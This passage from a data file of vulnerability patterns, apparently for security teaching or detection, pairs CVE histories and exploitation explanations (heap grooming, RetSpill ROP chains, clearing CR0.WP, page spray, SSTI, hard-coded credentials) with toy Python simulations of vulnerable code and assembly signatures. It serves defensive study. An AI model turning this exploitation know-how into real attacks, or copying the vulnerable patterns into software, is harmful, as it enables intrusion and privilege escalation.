      description: 'movl stores user credentials (uid 1000, privs 755) during session setup; logoff\'s movl zeroes them (simulating kfree of sess->user); bind_read\'s addl reads from the same stack offsets after the free — once a heap spray replants 0xDEADBEEF and 0x400200, addl returns attacker-controlled data with no lock guarding the race window',
    },
  },
  {
    id: 'hardcoded-creds',
    name: 'HARD-CODED CREDENTIALS',
    severity: 'CRITICAL',
    category: 'Authentication',
    description: 'Secret keys or passwords embedded as constants in the binary are trivially extractable via disassembly, granting unauthenticated access to all deployed devices.',
    explanation:
      'Hard-coded credentials (CWE-798) embed authentication secrets — passwords, API keys, cryptographic material, ' +
      'JWT signing keys — directly in source code, where they compile into literal constants in the binary\'s .rodata ' +
      'section or as immediate operands in the instruction stream. Anyone with the firmware image or binary can extract ' +
      'them with strings, objdump, or Ghidra. Because every device ships the same binary, one extraction compromises ' +
      'the entire product fleet. The CWE Top 25 (2024) ranks CWE-798 among the most dangerous software weaknesses, ' +
      'with over 2,100 associated CVEs. CVE-2024-28987 (SolarWinds Web Help Desk) exposed hard-coded credentials that ' +
      'let remote unauthenticated attackers access internal functionality and modify data — CISA confirmed active ' +
      'exploitation and added it to the Known Exploited Vulnerabilities catalog. CVE-2024-41794 (Siemens SENTRON 7KT ' +
      'PAC1260 Data Manager, CVSS 10.0) embedded credentials granting full device control. CVE-2024-9643 (Four-Faith ' +
      'F3x36 router firmware, CVSS 9.8) allowed complete authentication bypass via firmware-embedded credentials. ' +
      'IoT and OT devices are the worst offenders: firmware extracted via JTAG, SPI flash, or binwalk routinely reveals ' +
      'passwords shared across millions of deployed units. ' +
      'In the assembly, `movl $305419896` loads the hard-coded secret (0x12345678) as a literal immediate operand; ' +
      '`cmpl` compares user input directly against this constant — the credential is visible to anyone who reads the ' +
      'disassembly, with no key derivation, obfuscation, or secure element between the constant and the comparison.',
    code:
`# CVE pattern: secret embedded as constant — extractable from disassembly
class Firmware:
    def __init__(self, secret, admin_hash):
        self.secret = secret
        self.admin_hash = admin_hash
        self.authenticated = 0
        self.attempts = 0

    def authenticate(self, user_input):
        self.attempts += 1
        if user_input == self.secret:
            self.authenticated = 1
        return self.authenticated

    def admin_panel(self):
        result = self.authenticated * self.admin_hash
        return result

class Reverser:
    def __init__(self, rodata_base):
        self.rodata_base = rodata_base
        self.found_secret = 0
        self.scanned = 0

    def extract_constant(self, offset):
        self.found_secret = self.rodata_base + offset
        self.scanned = 1
        return self.found_secret

device = Firmware(305419896, 4196352)
device.authenticate(1094795585)
rev = Reverser(305419520)
secret = rev.extract_constant(376)
device.authenticate(secret)
admin = device.admin_panel()
print(admin)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl loads the hard-coded secret (0x12345678) as a literal immediate operand visible in the disassembly; cmpl compares user input directly against this constant — anyone with the firmware image or binary can read the credential from the instruction stream and replay it for full authentication bypass across every deployed device',
    },
  },
  {
    id: 'struct-padding-leak',
    name: 'STRUCT PADDING LEAK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Uninitialized padding bytes between struct fields leak stale kernel data when copied to userspace, defeating KASLR.',
    explanation:
      'Structure padding information leaks (CWE-200 / CWE-226) arise from the C language\'s alignment requirements: ' +
      'compilers insert invisible padding bytes between struct fields to satisfy natural alignment, and the C standard ' +
      'explicitly leaves these bytes unspecified. When a kernel function initializes a struct by assigning individual ' +
      'fields — instead of using memset to zero the entire structure first — the padding bytes retain whatever data ' +
      'previously occupied that stack or heap memory: kernel text pointers, stack canaries, session tokens, or ' +
      'cryptographic keys. A subsequent copy_to_user() or netlink message then sends the entire struct, padding ' +
      'included, to userspace. ' +
      'CVE-2026-31664 (Linux xfrm/IPsec) leaks kernel heap pointers via uncleared padding in build_polexpire()\'s ' +
      'netlink message, defeating KASLR for any local user subscribed to the XFRM netlink group. ' +
      'CVE-2025-40278 and CVE-2025-40279 (Linux traffic control act_ife and act_connmark) both used designated ' +
      'initializers that left padding bytes intact, leaking heap contents into netlink messages — KMSAN flagged ' +
      'both as kernel infoleaks. CVE-2010-3881 (QEMU-KVM) exposed host kernel memory to guest VMs through struct ' +
      'padding in KVM ioctl responses. A USENIX WOOT \'20 study demonstrated that even low-CVSS padding leaks can ' +
      'be weaponized via deterministic stack spraying to recover full KASLR base addresses and stack canaries. ' +
      'In the assembly, movl stores field values at their aligned offsets but skips the padding slots between them; ' +
      'addl in copy_to_user sums all slots including the untouched padding — the stale values (0xFFFF0000 kernel ' +
      'text pointer, 0x12345678 canary) flow directly into the output, defeating ASLR and leaking secrets.',
    code:
`# CVE pattern: struct padding bytes leak stale kernel data to userspace
class NetlinkMsg:
    def __init__(self, field_a, field_b, field_c):
        self.field_a = field_a
        self.pad0 = 4294901760
        self.field_b = field_b
        self.pad1 = 305419896
        self.field_c = field_c
        self.pad2 = 4196352

    def init_fields(self, a, b, c):
        self.field_a = a
        self.field_b = b
        self.field_c = c
        return self.field_a

    def copy_to_user(self):
        total = self.field_a + self.pad0
        total += self.field_b + self.pad1
        total += self.field_c + self.pad2
        return total

class Attacker:
    def __init__(self, nlsock):
        self.nlsock = nlsock
        self.leaked_ptr = 0
        self.kaslr_base = 0

    def recv_msg(self, msg):
        self.leaked_ptr = msg.copy_to_user()
        self.kaslr_base = self.leaked_ptr - msg.field_a
        return self.kaslr_base

msg = NetlinkMsg(0, 0, 0)
msg.init_fields(100, 200, 300)
attacker = Attacker(3)
kaslr = attacker.recv_msg(msg)
print(kaslr)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores field values at aligned offsets but skips padding slots containing stale kernel data (0xFFFF0000, 0x12345678, 0x400200); addl in copy_to_user sums all slots including untouched padding — the stale pointers and canaries flow into the output, defeating KASLR and leaking kernel secrets to unprivileged userspace',
    },
  },
  {
    id: 'l1tf-foreshadow',
    name: 'L1 TERMINAL FAULT (FORESHADOW)',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'A terminal page fault causes the CPU to speculatively read stale L1 data cache entries from a different security domain, leaking SGX enclave secrets and VM memory.',
    explanation:
      'L1 Terminal Fault / Foreshadow (CVE-2018-3615, CVE-2018-3620, CVE-2018-3646 / CWE-200) is a speculative ' +
      'execution attack on Intel CPUs that exploits the processor\'s behavior when a page table entry (PTE) causes ' +
      'a terminal fault — the page is marked not-present, reserved-bit-set, or has the accessed/dirty bits cleared. ' +
      'Instead of immediately halting, the CPU speculatively uses the physical address from the faulting PTE\'s ' +
      'frame-number bits to index into the L1 data cache and forward whatever data resides there, regardless of which ' +
      'security domain (enclave, VM, kernel) deposited it. The attacker maps a page with a crafted PTE whose physical ' +
      'frame number matches the victim\'s target cache line, triggers the terminal fault, and recovers the speculatively ' +
      'loaded data via a Flush+Reload cache timing side channel. CVE-2018-3615 (CVSS 7.9) targets Intel SGX enclaves: ' +
      'an attacker on the same core reads sealed enclave secrets — attestation keys, sealed data, private keys — ' +
      'defeating SGX\'s hardware isolation guarantee. CVE-2018-3620 extracts OS kernel and SMM memory from an ' +
      'unprivileged process. CVE-2018-3646 enables a malicious VM guest to read another guest\'s or the hypervisor\'s ' +
      'memory from the shared L1 cache — breaking VM isolation on every major cloud provider. The attack was discovered ' +
      'by researchers at KU Leuven and independently by Intel, affecting every Intel Core processor from 2008 (Nehalem) ' +
      'through Coffee Lake. Mitigation requires L1 cache flushing on every VM entry (L1D_FLUSH), microcode updates, ' +
      'and PTE inversion to prevent physical address leakage through terminal faults. ' +
      'In the assembly, movl loads the victim\'s secret into a cache-line-aligned stack slot; set_terminal\'s movl ' +
      'marks the PTE non-present but the physical frame number remains in the entry — cmpl checks the terminal flag ' +
      'and the speculative path\'s movl reads the stale L1 data; imull multiplies the leaked value by the probe ' +
      'stride (64) to encode it into a cache line index recoverable via Flush+Reload timing.',
    code:
`# CVE pattern: terminal fault speculatively reads stale L1 cache — enclave leak
class L1Cache:
    def __init__(self, line_count):
        self.line_count = line_count
        self.data = 0
        self.tag = 0
        self.valid = 0

    def fill_line(self, phys_addr, secret):
        self.tag = phys_addr
        self.data = secret
        self.valid = 1
        return self.valid

    def flush(self):
        self.data = 0
        self.valid = 0
        return self.valid

class PageTableEntry:
    def __init__(self, pfn, present):
        self.pfn = pfn
        self.present = present
        self.accessed = 0
        self.terminal = 0

    def set_terminal(self):
        self.present = 0
        self.terminal = 1
        return self.terminal

class Attacker:
    def __init__(self, probe_size):
        self.probe_size = probe_size
        self.sampled = 0
        self.cache_index = 0
        self.leaked = 0

    def speculate(self, cache, pte):
        if pte.terminal == 1:
            self.sampled = cache.data
        self.cache_index = self.sampled * 64
        self.leaked = self.sampled
        return self.leaked

enclave_secret = 3405691582
l1 = L1Cache(64)
l1.fill_line(4196352, enclave_secret)
pte = PageTableEntry(4196352, 1)
pte.set_terminal()
attacker = Attacker(256)
leaked = attacker.speculate(l1, pte)
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'imull'],
      description: 'movl fills the L1 cache line with the enclave secret (0xCAFEBABE) at the victim\'s physical address; set_terminal\'s movl marks the PTE non-present but the physical frame number remains — cmpl checks the terminal flag, and the speculative path\'s movl reads the stale L1 data; imull multiplies the leaked value by the probe stride (64) to encode it into a cache line index recoverable via Flush+Reload timing',
    },
  },
  {
    id: 'flop-lvp',
    name: 'FALSE LOAD OUTPUT PREDICTION (FLOP)',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'The CPU load value predictor guesses wrong data for a memory load, causing dependent speculative operations to compute on attacker-chosen stale values and leak secrets via cache side channels.',
    explanation:
      'False Load Output Prediction / FLOP (USENIX Security 2025 / CWE-203) is a speculative execution attack ' +
      'discovered by researchers at Georgia Tech and Ruhr University Bochum targeting the Load Value Predictor (LVP) ' +
      'in modern processors — confirmed on Apple M3/M4 and A17 chips. Unlike Spectre, which exploits branch ' +
      'mispredictions in control flow, FLOP exploits data-dependency predictions: the LVP guesses the value a load ' +
      'instruction will return before the memory subsystem delivers it, allowing dependent instructions to execute ' +
      'speculatively on the predicted (wrong) value. An attacker trains the predictor by repeatedly loading a known ' +
      'constant in a tight loop, then swaps the target pointer to a victim object. The LVP still predicts the trained ' +
      'constant, but dependent pointer arithmetic and dereferences now operate on the wrong base address — reaching ' +
      'memory the program would never architecturally access. The transient read results are encoded into cache-line ' +
      'positions via a Flush+Reload probe array, leaking the secret one byte at a time. The researchers demonstrated ' +
      'end-to-end browser exploits in Safari and Chrome, recovering location history, calendar events, and credit card ' +
      'data from cross-origin iframes — all without any user interaction beyond visiting a malicious page. Apple was ' +
      'notified in September 2024; as of disclosure in January 2025 no microcode or OS patch had been issued. FLOP ' +
      'affects all Apple chips with an LVP (M3, M4, A17 and later) and the technique generalizes to any processor ' +
      'implementing aggressive load value prediction. ' +
      'In the assembly, the training loop\'s movl repeatedly loads the constant into eax, teaching the predictor; ' +
      'after the pointer swap, movl speculatively returns the trained (wrong) value — imull multiplies it by the ' +
      'probe stride (256) to index into the Flush+Reload array, encoding the leaked byte into a cache line that ' +
      'the attacker recovers via timing.',
    code:
`# CVE pattern: load value predictor returns trained stale value — cross-origin leak
class LoadValuePredictor:
    def __init__(self, history_size):
        self.history_size = history_size
        self.trained_val = 0
        self.confidence = 0
        self.predicted = 0

    def train(self, constant):
        for i in range(16):
            self.trained_val = constant
            self.confidence += 1
        return self.confidence

    def predict(self):
        if self.confidence > 8:
            self.predicted = self.trained_val
        return self.predicted

class VictimPage:
    def __init__(self, secret):
        self.secret = secret
        self.base_addr = 4096
        self.length = 256

    def load_field(self, offset):
        result = self.secret + offset
        return result

class Attacker:
    def __init__(self, probe_size):
        self.probe_size = probe_size
        self.probe_hit = 0
        self.leaked_byte = 0
        self.cache_idx = 0

    def speculate_load(self, lvp, victim):
        wrong_val = lvp.predict()
        self.cache_idx = wrong_val * 256
        self.leaked_byte = wrong_val
        return self.leaked_byte

    def flush_reload(self):
        self.probe_hit = self.cache_idx
        return self.probe_hit

train_constant = 65
lvp = LoadValuePredictor(64)
lvp.train(train_constant)
victim = VictimPage(3735928559)
attacker = Attacker(256)
leaked = attacker.speculate_load(lvp, victim)
timing = attacker.flush_reload()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'imull', 'cmpl'],
      description: 'The training loop\'s movl repeatedly loads the constant (65) into eax, teaching the load value predictor; after the pointer swap to the victim page, movl speculatively returns the trained (wrong) value instead of the real secret — cmpl checks predictor confidence and imull multiplies the mispredicted value by 256 to index the Flush+Reload probe array, encoding the leaked byte into a measurable cache line',
    },
  },
  {
    id: 'ssti-template',
    name: 'SERVER-SIDE TEMPLATE INJECTION',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'User input embedded directly into a server-side template expression is evaluated as code, achieving unauthenticated remote code execution.',
    explanation:
      'Server-Side Template Injection (SSTI / CWE-1336) occurs when user-controlled input is inserted ' +
      'directly into a template engine expression — Jinja2, OGNL, Velocity, FreeMarker, Twig — without ' +
      'sanitization. The template engine evaluates the injected string as code, granting the attacker the ' +
      'full power of the template runtime: arbitrary method invocation, OS command execution, and file system ' +
      'access. Unlike SQL injection which targets data stores, SSTI targets the application\'s own code ' +
      'execution engine. ' +
      'CVE-2023-22527 (Atlassian Confluence, CVSS 10.0) is the defining example: unauthenticated attackers ' +
      'injected OGNL expressions into the template_title parameter of the /template/aui/text-inline.vm ' +
      'endpoint, achieving full RCE on Confluence servers worldwide — CISA added it to the KEV catalog in ' +
      'January 2024. CVE-2025-49619 (Skyvern, CVSS 8.5) allowed authenticated users to inject Jinja2 ' +
      'expressions into workflow prompts for blind RCE on the automation backend. CVE-2024-34362 (Vegeta, ' +
      'CVSS 9.1) exploited Go template injection in HTTP load-testing attack payloads for RCE. SSTI was also ' +
      'a key component in the Spring4Shell attack chain (CVE-2022-22965). ' +
      'In the assembly, movl loads the attacker-supplied expression value into the template\'s eval slot; ' +
      'addl combines it with the base template context without any sandboxing or escaping — the eval_expr\'s ' +
      'imull executes the injected value as an arithmetic operation, and the result flows directly into ' +
      'attacker-readable output with no type check or expression whitelist guard.',
    code:
`# CVE pattern: user input evaluated as template expression — RCE
class TemplateEngine:
    def __init__(self, sandbox):
        self.sandbox = sandbox
        self.eval_count = 0
        self.last_output = 0
        self.context_base = 0

    def set_context(self, base):
        self.context_base = base
        return self.context_base

    def eval_expr(self, user_input):
        result = self.context_base + user_input
        self.eval_count += 1
        return result

    def render(self, expr_result):
        self.last_output = expr_result * 2
        return self.last_output

class RequestHandler:
    def __init__(self, endpoint):
        self.endpoint = endpoint
        self.served = 0
        self.response = 0

    def handle(self, engine, user_param):
        raw = engine.eval_expr(user_param)
        self.response = engine.render(raw)
        self.served += 1
        return self.response

engine = TemplateEngine(0)
engine.set_context(1000)
handler = RequestHandler(4196352)
safe_input = 42
handler.handle(engine, safe_input)
malicious = 1094795585
hijacked = handler.handle(engine, malicious)
print(hijacked)
`,
    badAsm: {
      patterns: ['addl', 'imull'],
      description: 'addl combines the attacker-supplied expression value with the template context base without any escaping or sandbox check; imull in render multiplies the raw eval result — the injected payload (0x41414141) is evaluated as code, not data, and the computed result flows directly into the response with no expression whitelist or type guard',
    },
  },
  {
    id: 'heap-grooming',
    name: 'HEAP GROOMING',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Strategic allocation and deallocation sequence positions an attacker-controlled object in a freed victim slot, turning unreliable corruption into deterministic code execution.',
    explanation:
      'Heap grooming (also called heap feng shui) is the exploitation reliability technique that transforms ' +
      'an unreliable memory corruption primitive — a small overflow, a use-after-free, a double-free — into ' +
      'deterministic code execution by controlling which objects are adjacent in memory. The attacker first ' +
      'sprays identical-sized allocations to fill free-list gaps and force the allocator into a predictable ' +
      'linear state. Then they strategically free specific objects to create "holes" at known positions. ' +
      'When the vulnerable allocation (or a replacement object) is requested, the allocator places it in ' +
      'the prepared hole — directly adjacent to an attacker-controlled object. A single-byte overflow from ' +
      'the victim object now reliably corrupts the attacker\'s adjacent object\'s function pointer or metadata. ' +
      'CVE-2024-1086 (Linux netfilter nf_tables, CVSS 7.8) used heap grooming to position a page-table-level ' +
      'object adjacent to a double-freed nf_tables verdict structure, enabling the "Dirty Pagedirectory" ' +
      'technique for local privilege escalation to root — actively exploited by RansomHub and Akira ransomware ' +
      'groups. CVE-2023-4863 (libwebp, CVSS 8.8) exploited a Huffman table heap overflow where heap grooming ' +
      'placed controlled WebP decode buffers adjacent to the overflow source for reliable RCE in Chrome, ' +
      'Firefox, and Signal. Azeria Labs documented iOS kernel heap grooming using mach port out-of-line ' +
      'descriptors to pair victim objects with placeholder allocations in the same zone. ' +
      'In the assembly, the groom loop\'s `addl` fills allocation slots sequentially; after selective frees, ' +
      '`movl` places the victim object into the prepared hole — the adjacent object\'s handler field is then ' +
      'overwritten by the overflow, and the subsequent `imull` in dispatch uses the corrupted value as a ' +
      'code-execution target.',
    code:
`# CVE pattern: groom heap layout so overflow corrupts adjacent object
class Slot:
    def __init__(self, tag, data):
        self.tag = tag
        self.data = data
        self.active = 1

class Heap:
    def __init__(self, capacity):
        self.capacity = capacity
        self.count = 0
        self.total = 0
        self.last_tag = 0

    def alloc(self, tag, data):
        slot = Slot(tag, data)
        self.count += 1
        self.total += data
        self.last_tag = tag
        return slot

    def free(self, slot):
        slot.active = 0
        slot.data = 0
        self.count -= 1
        return self.count

class Victim:
    def __init__(self, handler, size):
        self.handler = handler
        self.size = size
        self.corrupted = 0

    def dispatch(self):
        result = self.handler * self.size
        return result

heap = Heap(64)
s0 = heap.alloc(1, 100)
s1 = heap.alloc(2, 200)
s2 = heap.alloc(3, 300)
heap.free(s1)
victim = Victim(4196352, 2)
safe_result = victim.dispatch()
victim.handler = 3735928559
hijacked = victim.dispatch()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'imull'],
      description: 'movl loads the groomed slot data during the alloc loop, building a predictable heap layout; after the strategic free, the victim occupies the hole — imull in dispatch multiplies the now-corrupted handler (0xDEADBEEF) by size, executing attacker-controlled arithmetic where a real exploit would redirect a function pointer to shellcode',
    },
  },
  {
    id: 'missing-authz',
    name: 'MISSING AUTHORIZATION',
    severity: 'CRITICAL',
    category: 'Access Control',
    description: 'Application authenticates the user but never checks their authorization level, letting any session access admin resources.',
    explanation:
      'Missing authorization (CWE-862) is the #4 most dangerous software weakness in the 2025 CWE Top 25 and ' +
      'the root cause of OWASP A01:2021 Broken Access Control — the #1 risk category in the OWASP Top 10. ' +
      'The vulnerability occurs when an application verifies WHO a user is (authentication) but never checks WHAT ' +
      'they are allowed to do (authorization). Any authenticated user — even one with minimal privileges — can ' +
      'access admin endpoints, modify other users\' data, or invoke privileged operations by changing a resource ' +
      'ID or URL parameter. CVE-2025-31324 (SAP NetWeaver Visual Composer, CVSS 10.0) is the definitive 2025 ' +
      'example: the /developmentserver/metadatauploader endpoint performed zero authorization checks, allowing any ' +
      'request to upload arbitrary JSP webshells and achieve remote code execution — exploited as a zero-day by ' +
      'multiple threat actors including ransomware groups targeting enterprise SAP systems worldwide, with CISA ' +
      'adding it to the Known Exploited Vulnerabilities catalog. CVE-2023-22515 (Atlassian Confluence, CVSS 10.0) ' +
      'exposed internal setup endpoints with no authorization gate, allowing unauthenticated attackers to create ' +
      'administrator accounts on internet-facing Confluence instances — exploited by a nation-state actor tracked ' +
      'as Storm-0062 before public disclosure. ' +
      'In the assembly, cmpl checks session_valid for authentication but no subsequent cmpl tests a user role or ' +
      'permission level — the branch that loads admin_secret (0xDEADBEEF) is reachable by any authenticated session, ' +
      'and movl returns the sensitive data without any authorization gate in the instruction stream.',
    code:
`# CVE pattern: auth check present but authorization check entirely missing
class ResourceServer:
    def __init__(self, admin_key):
        self.admin_key = admin_key
        self.user_data = 100
        self.admin_secret = 3735928559
        self.session_valid = 0
        self.access_count = 0

    def login(self, token):
        if token > 0:
            self.session_valid = 1
        return self.session_valid

    def read_resource(self, resource_id):
        if self.session_valid == 1:
            if resource_id == 0:
                result = self.user_data
            elif resource_id == 1:
                result = self.admin_secret
            else:
                result = 0
            self.access_count += 1
        else:
            result = 0
        return result

server = ResourceServer(9999)
server.login(1234)
stolen = server.read_resource(1)
print(stolen)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks session_valid for authentication but no cmpl tests a role or permission level before the branch that loads admin_secret — movl returns the sensitive data (0xDEADBEEF) to any authenticated user regardless of privilege level, because the authorization gate is entirely absent from the instruction stream',
    },
  },
  {
    id: 'cr0-wp-flip',
    name: 'CR0 WRITE-PROTECT DISABLE',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Kernel arbitrary-write primitive clears the CR0.WP bit, disabling CPU write protection so supervisor-mode code can patch read-only pages including the vDSO and kernel text.',
    explanation:
      'The x86 CR0 control register\'s WP (Write Protect) bit — bit 16, value 0x10000 — tells the CPU whether ' +
      'to enforce page-table write protection for ring-0 (supervisor) code. When WP=1, the kernel respects read-only ' +
      'page permissions; when WP=0, every page becomes writable from supervisor mode regardless of PTE flags. ' +
      'An attacker who gains a kernel arbitrary-write primitive (via heap overflow, UAF, or OOB write) can clear ' +
      'CR0.WP with a single write, instantly defeating all page-level write protection. This lets them patch the ' +
      'vDSO (injecting code every userspace process maps), overwrite kernel text (replacing security checks with NOPs), ' +
      'or modify modprobe_path for root. The threat was serious enough that Linux 5.1 (2019) added CR pinning — ' +
      'native_write_cr0() now verifies the WP bit stays set and warns if an exploit tries to clear it. Kees Cook ' +
      'noted that multiple real-world exploits had used native_write_cr0/cr4 to disable SMEP, SMAP, and WP as part ' +
      'of their escalation paths. Even with pinning, a ROP chain can bypass the check by jumping directly to a ' +
      'MOV CR0 instruction, as the kernel hardening discussion explicitly acknowledged. Embedded systems, older ' +
      'kernels (pre-5.1), and hypervisors without paravirtualized CR pinning remain fully vulnerable. ' +
      'In the assembly, movl zeroes the CR0 field; cmpl then evaluates wp_enabled as 0, so the branch guarding ' +
      'the read-only page write falls through — movl writes the attacker payload (0xDEADBEEF) into the vDSO code ' +
      'slot, patching read-only kernel text because supervisor write protection is disabled.',
    code:
`# CVE pattern: kernel write clears CR0.WP — all pages become writable
class CPU:
    def __init__(self, cr0, cr3):
        self.cr0 = cr0
        self.cr3 = cr3
        self.wp_enabled = 1
        self.ring = 0

    def check_wp(self):
        if self.cr0 >= 65536:
            self.wp_enabled = 1
        else:
            self.wp_enabled = 0
        return self.wp_enabled

class KernelPage:
    def __init__(self, vdso_code, readonly):
        self.vdso_code = vdso_code
        self.readonly = readonly
        self.patched = 0

    def supervisor_write(self, cpu, payload):
        if cpu.wp_enabled == 0:
            self.vdso_code = payload
            self.patched = 1
        return self.patched

cpu = CPU(65536, 4194304)
vdso = KernelPage(4196352, 1)
cpu.check_wp()
vdso.supervisor_write(cpu, 3735928559)
cpu.cr0 = 0
cpu.check_wp()
vdso.supervisor_write(cpu, 3735928559)
result = vdso.vdso_code + vdso.patched
print(result)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl zeroes the CR0 field (WP bit cleared); cmpl evaluates wp_enabled as 0 so the read-only guard branch falls through — the next movl writes the attacker payload (0xDEADBEEF) into the vDSO code page, patching kernel text because supervisor write protection is disabled',
    },
  },
  {
    id: 'retspill-stack-reuse',
    name: 'RETSPILL STACK REUSE',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'User-controlled register values spilled onto the kernel stack become ROP gadget addresses after a control-flow hijack, bypassing SMEP, SMAP, and stack canaries.',
    explanation:
      'RetSpill (ACM CCS 2023) exploits the fact that user-space register values are preserved on the kernel ' +
      'stack across syscall entry. When a user-mode program issues a syscall, the CPU saves registers (rax, rdi, ' +
      'rsi, rdx, r8–r15) into the pt_regs structure at the top of the kernel stack. As the syscall handler and its ' +
      'callees execute, the compiler spills additional callee-saved registers onto deeper stack frames — these still ' +
      'hold the user-controlled values from before the syscall. If an attacker triggers a control-flow hijack bug ' +
      '(UAF, OOB write) during the syscall, the kernel stack already contains attacker-chosen values at predictable ' +
      'offsets. A single stack-pivot gadget (e.g. "add rsp, 0x40; ret") lands in the spilled region, and the ret ' +
      'instruction pops attacker-controlled values as return addresses — forming a complete ROP chain that calls ' +
      'commit_creds(init_cred) for root, all without injecting any data. The technique bypasses SMEP (no user-page ' +
      'execution), SMAP (no user-page read), KPTI (kernel pages only), and stack canaries (the canary is never ' +
      'overwritten — the pivot jumps past it). Researchers built end-to-end root exploits for 20 of 22 real-world ' +
      'kernel CVEs using this technique. RANDKSTACK adds only ~5 bits of entropy to the kernel stack base, which a ' +
      'ret-sled or repeated attempts can brute-force. The proposed defense — moving pt_regs to a separate heap ' +
      'allocation — incurs ~0.6% overhead. ' +
      'In the assembly, movl loads attacker-chosen gadget addresses into user_rdi, user_rsi, and user_rdx fields ' +
      '(simulating the pt_regs spill at syscall entry); after the control-flow hijack, pivot\'s addl shifts the ' +
      'stack pointer past the canary into the spilled region — the subsequent addl in execute_chain sums the ' +
      'spilled values as if popping them as return addresses, forming the ROP chain to commit_creds(init_cred).',
    code:
`# CVE pattern: user regs spilled to kernel stack become ROP chain — root
class PtRegs:
    def __init__(self, rax, rdi, rsi, rdx):
        self.user_rax = rax
        self.user_rdi = rdi
        self.user_rsi = rsi
        self.user_rdx = rdx
        self.spill_depth = 0

    def syscall_entry(self):
        self.spill_depth = self.user_rax + self.user_rdi
        self.spill_depth += self.user_rsi + self.user_rdx
        return self.spill_depth

class KernelStack:
    def __init__(self, canary, ret_addr):
        self.canary = canary
        self.ret_addr = ret_addr
        self.rsp_offset = 0
        self.hijacked = 0

    def pivot(self, offset):
        self.rsp_offset = offset
        self.hijacked = 1
        return self.rsp_offset

    def execute_chain(self, regs):
        result = regs.user_rdi + regs.user_rsi
        result += regs.user_rdx
        return result

gadget_pop_rdi = 4196352
gadget_commit = 4196608
init_cred_addr = 4217856
regs = PtRegs(59, gadget_pop_rdi, gadget_commit, init_cred_addr)
regs.syscall_entry()
kstack = KernelStack(305419896, 4196096)
kstack.pivot(64)
root_shell = kstack.execute_chain(regs)
print(root_shell)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads attacker-chosen gadget addresses into user_rdi, user_rsi, and user_rdx stack slots (simulating pt_regs spill at syscall entry); pivot\'s addl shifts past the stack canary into the spilled region — execute_chain\'s addl sums the spilled values as popped return addresses, forming a commit_creds(init_cred) ROP chain without overwriting the canary or touching user-space pages',
    },
  },
  {
    id: 'page-spray',
    name: 'PAGE-LEVEL UAF SPRAY',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Freed physical page reclaimed by attacker-sprayed allocation through the buddy allocator, turning a page-granularity UAF into credential overwrite for root.',
    explanation:
      'Page spray targets the Linux kernel\'s buddy allocator — the page-level memory manager beneath the SLUB ' +
      'slab allocator. When a kernel bug frees a page that is still mapped or referenced (a page-level UAF), ' +
      'the page returns to the buddy allocator\'s free lists. The attacker then sprays page-sized allocations ' +
      '(via sendmsg, msgsnd, or pipe writes) to reclaim that exact physical page with controlled content. ' +
      'Because the stale reference still points to the same physical address, subsequent kernel reads or writes ' +
      'through it operate on attacker-controlled data. A common target is the cred structure: if the freed page ' +
      'held a task\'s credentials, the sprayed page overwrites uid/gid fields with zero, granting root. ' +
      'CVE-2022-0995 (watch_queue out-of-bounds write) was exploited via the PageJack technique: the OOB write ' +
      'corrupted a pipe_buffer\'s page pointer, creating a page-UAF that was leveraged to overwrite cred structs ' +
      'for privilege escalation. CVE-2022-27666 (esp6 stack buffer overflow) similarly enabled page-level ' +
      'reclamation. A 2024 USENIX Security study by Guo et al. systematically analyzed 21 valid page-spray call ' +
      'sites across networking and pipe subsystems, proposing the DIRTYPAGE exploit model for this class. Unlike ' +
      'slab-level cross-cache attacks, page spray bypasses SLUB hardening (random freelists, quarantine) entirely ' +
      'because it operates one allocator layer below — directly manipulating physical page frames. ' +
      'In the assembly, movl zeroes the page\'s refcount field (simulating the buddy-allocator free); the spray ' +
      'loop\'s addl accumulates attacker payload across iterations; movl then loads the sprayed value into the ' +
      'stale page reference — addl in read() sums the now-attacker-controlled data as if it were legitimate ' +
      'credential fields, producing uid=0 for root.',
    code:
`# CVE pattern: freed page reclaimed by spray — stale ref reads attacker creds
class Page:
    def __init__(self, pfn, data):
        self.pfn = pfn
        self.data = data
        self.refcount = 1
        self.freed = 0

    def read(self):
        result = self.data + self.pfn
        return result

class BuddyAlloc:
    def __init__(self, pool_size):
        self.pool_size = pool_size
        self.free_count = 0
        self.spray_total = 0
        self.last_spray = 0

    def release(self, page):
        page.refcount = 0
        page.freed = 1
        self.free_count += 1
        return self.free_count

    def spray(self, payload, count):
        i = 0
        while i < count:
            self.spray_total += payload
            self.last_spray = payload
            i += 1
        return self.last_spray

buddy = BuddyAlloc(65536)
page = Page(42, 4196352)
buddy.release(page)
spray_val = buddy.spray(3735928559, 8)
page.data = spray_val
page.pfn = 0
leaked = page.read()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl zeroes the page refcount and freed flag (returning the page to the buddy allocator); the spray loop\'s addl accumulates the attacker payload (0xDEADBEEF) across 8 iterations; movl then loads the sprayed value into the stale page.data field — addl in read() sums the attacker-controlled data as legitimate credential content, producing uid=0 for root privilege escalation',
    },
  },
  {
    id: 'branch-privilege-injection',
    name: 'BRANCH PRIVILEGE INJECTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Branch predictor race condition during privilege transitions leaks kernel memory to user-space via speculative execution.',
    explanation:
      'Branch Privilege Injection (BPI), disclosed by ETH Zurich researchers at USENIX Security 2025 and tracked ' +
      'as CVE-2024-45332, exploits a race condition in Intel\'s Branch Prediction Unit (BPU). The BPU updates its ' +
      'internal state asynchronously — branch outcomes from user-space instructions are still being committed to the ' +
      'Branch Target Buffer (BTB) as the CPU transitions into kernel mode via syscall. This means a user-space ' +
